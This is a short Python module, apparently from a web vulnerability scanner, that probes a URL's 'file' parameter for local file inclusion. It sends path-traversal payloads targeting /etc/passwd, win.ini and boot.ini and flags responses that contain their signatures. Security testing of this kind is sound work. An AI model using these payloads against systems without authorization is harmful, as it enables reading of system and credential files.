import aiohttp
from typing import List, Dict, Any
from utils.urltools import set_query_param

# LFI: test common path payloads, check for OS file signatures (passwd, windows ini)
LFI_PAYLOADS = [
    "../../../../etc/passwd",
    "../../../../../etc/passwd",
    "..\\..\\..\\windows\\win.ini",
    "..\\..\\..\\boot.ini",
]

INDICATORS = ["root:x:0:0:", "/bin/bash", "[extensions]", "[fonts]"]

async def test_lfi(session: aiohttp.ClientSession, url: str) -> List[Dict[str, Any]]:
    findings = []
    param = "file"
    for p in LFI_PAYLOADS:
        u = set_query_param(url, param, p)
        try:
            async with session.get(u, timeout=aiohttp.ClientTimeout(total=12)) as r:
                if r.status >= 400:
                    continue
                text = await r.text(errors='ignore')
                # look for known file contents
                for ind in INDICATORS:
                    if ind in text:
                        findings.append({
                            "vuln_type": "LFI",
                            "severity": "high",
                            "proof_url": u,
                            "payload": p,
                            "evidence": f"Matched indicator: {ind}"
                        })
                        return findings
        except Exception:
            continue
    return findings